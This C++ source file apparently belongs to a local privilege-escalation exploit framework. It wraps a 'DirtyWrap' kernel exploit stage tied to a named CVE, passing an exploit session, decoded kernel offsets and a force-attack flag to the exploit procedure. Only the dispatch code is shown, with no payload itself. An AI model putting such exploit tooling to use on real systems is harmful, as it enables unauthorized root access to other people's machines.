#include "session/backend/cve_2026_145930_backend.hpp"

namespace lsprivilege::session::backend {
    template <class Middleware>
        requires route::NoMiddleware<Middleware>
    StageResult DirtyWrapPolicy::run(ExploitSession &session,
                                     const profile::kernel_offsets &decoded,
                                     const char *debug_dir, bool force_attack,
                                     VictimChain &chain) {
        (void) chain;
        return dirtywrap::DirtyWrapProcedure::run(
                session, decoded, debug_dir, force_attack,
                dirtywrap_config_from_settings(decoded.dirtywrap));
    }

    template StageResult DirtyWrapPolicy::run<route::NoMiddlewarePolicy>(
            ExploitSession &, const profile::kernel_offsets &, const char *,
            bool, VictimChain &);
} // namespace lsprivilege::session::backend
